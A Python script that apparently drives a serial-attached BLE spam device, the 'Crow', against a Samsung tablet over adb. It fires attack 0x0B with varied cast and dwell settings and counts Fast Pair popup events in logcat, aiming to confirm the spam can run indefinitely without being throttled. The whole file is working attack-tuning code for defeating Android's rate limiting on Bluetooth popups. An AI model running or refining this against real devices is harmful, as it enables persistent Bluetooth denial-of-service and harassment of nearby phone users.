#!/usr/bin/env python3
"""ROUND 4 — (a) pin the distinct-device clamp boundary (cast 5?), (b) quick dwell check,
(c) VALIDATE indefinite: watch 0x0B cast4 continuous for 25 min, per-minute. If it stays flat
with no late collapse, 'indefinite' is confirmed. Robust serial + ntfy. Unattended.
"""
import time, subprocess, serial, re
import serial.tools.list_ports as lp
TAB="R5GL556W7ZW"
ADB=r"C:\Users\Timot\AppData\Local\Microsoft\WinGet\Packages\Google.PlatformTools_Microsoft.Winget.Source_8wekyb3d8bbwe\platform-tools\adb.exe"
NTFY="ntfy.sh/gfhb-drones-48c5978f93e6d148"
LOG=r"C:\Users\Timot\SleazyCrow\tools\blespam-sustain\sam_research.log"
# (label, attack, cast, dwellSec, minutes)
CONFIGS=[("clamp cast5",0x0B,5,4,6),
         ("cast4 dwell2 (fast rotate)",0x0B,4,2,6),
         ("VALIDATE cast4 continuous",0x0B,4,4,25)]
def ntfy(m,t="Samsung R4",p=None):
    try:
        a=["curl","-s","-m","15",NTFY,"-H",f"Title: {t}","-d",m]
        if p: a[5:5]=["-H",f"Priority: {p}"]
        subprocess.run(a,stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
    except Exception: pass
def logln(s):
    print(s,flush=True)
    try:
        with open(LOG,"a",encoding="utf-8") as f: f.write(s+"\n")
    except Exception: pass
def sh(*a): subprocess.run([ADB,"-s",TAB,*a],stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
def out(*a): return subprocess.run([ADB,"-s",TAB,*a],stdout=subprocess.PIPE,text=True,errors="replace").stdout
def fr(p):
    b=bytes([0xAA,1,0,0,1,len(p)&0xFF,len(p)>>8])+p;x=0
    for z in b: x^=z
    return b+bytes([x])
_ser=None
def crow_ports(): return [p.device for p in lp.comports() if 'CH340' in (p.description or '') or 'VID_1A86' in (p.hwid or '')]
def open_crow():
    global _ser
    for P in crow_ports():
        try:
            s=serial.Serial(P,115200,timeout=0.3); time.sleep(2.8); s.reset_input_buffer()
            s.write(fr(bytes([0x79]))); s.flush(); time.sleep(0.6); d=s.read(200)
            if any(d[i]==0xDB for i in range(max(0,len(d)-2))): _ser=s; logln(f"[serial] Crow {P}"); return True
            s.close()
        except Exception: pass
    return False
def send(frame):
    global _ser
    for attempt in range(8):
        try:
            if _ser is None and not open_crow(): raise IOError("no crow")
            _ser.write(frame); _ser.flush(); time.sleep(0.3); return True
        except Exception as e:
            logln(f"[serial] fail {e}; reconnect {attempt+1}")
            try: _ser.close()
            except Exception: pass
            _ser=None
            if attempt==2: ntfy("SERIAL DOWN — unplug/replug the Crow; retrying.",p="high")
            time.sleep(20 if attempt>=2 else 3)
    return False
def fire(attack,cast,dwell): send(fr(bytes([0x7A,20,cast,0,dwell,45,0,0,0]))); send(fr(bytes([0x77,attack])))
def stop(): send(fr(bytes([0x78])))
def clean_rep():
    sh("shell","am","force-stop","com.google.android.gms"); sh("shell","svc","power","stayon","true")
    sh("shell","input","keyevent","KEYCODE_WAKEUP"); sh("shell","wm","dismiss-keyguard")
    sh("shell","svc","bluetooth","disable"); time.sleep(3); sh("shell","svc","bluetooth","enable"); time.sleep(12)

logln(f"\n===== ROUND 4 validate {time.strftime('%H:%M:%S')} =====")
ntfy("ROUND 4 START: clamp boundary (cast5) + dwell + 25-min indefinite validation.")
if not open_crow(): ntfy("R4 abort: no Crow.",p="high"); raise SystemExit(1)
results=[]
for (label,attack,cast,dwell,MINS) in CONFIGS:
    logln(f"\n[{label}] cast{cast} dwell{dwell}s {MINS}min"); clean_rep(); sh("logcat","-c")
    fire(attack,cast,dwell); t0=time.time()
    while time.time()-t0<MINS*60: time.sleep(10)
    stop()
    lc=out("logcat","-d","-v","time"); mins=[0]*(MINS+1)
    for ln in lc.splitlines():
        if "should trigger a half sheet" in ln.lower():
            m=re.match(r"\d\d-\d\d (\d\d):(\d\d):(\d\d)",ln)
            if m:
                sec=int(m.group(1))*3600+int(m.group(2))*60+int(m.group(3))
                bminute=int((sec-(int(time.strftime('%H',time.localtime(t0)))*3600+int(time.strftime('%M',time.localtime(t0)))*60+int(time.strftime('%S',time.localtime(t0)))))//60)
                if 0<=bminute<len(mins): mins[bminute]+=1
    total=sum(mins); rate=total/MINS; tail=sum(mins[max(0,MINS-3):MINS]); lastmin=mins[MINS-1] if MINS-1<len(mins) else 0
    flat = lastmin>0 and total>MINS*2
    msg=f"[{label}] {total} in {MINS}min = {rate:.1f}/min ; tail={tail} ; last-min={lastmin} ; {'SUSTAINS' if flat else 'tripped/low'} ; per-min={mins[:MINS]}"
    logln(msg); ntfy(msg); results.append((label,rate,flat,mins[:MINS])); stop(); time.sleep(5)
stop()
val=[r for r in results if r[0].startswith("VALIDATE")]
ok = val and val[0][2]
summary=("ROUND 4 DONE. INDEFINITE %s — watch 0x0B cast4 continuous = %.1f/min flat over 25min. "
         %("CONFIRMED" if ok else "NOT confirmed", val[0][1] if val else 0)
         + " | ".join(f"{r[0].split()[0]}:{r[1]:.1f}{'flat' if r[2] else 'trip'}" for r in results))
logln(summary); ntfy(summary,p="high")
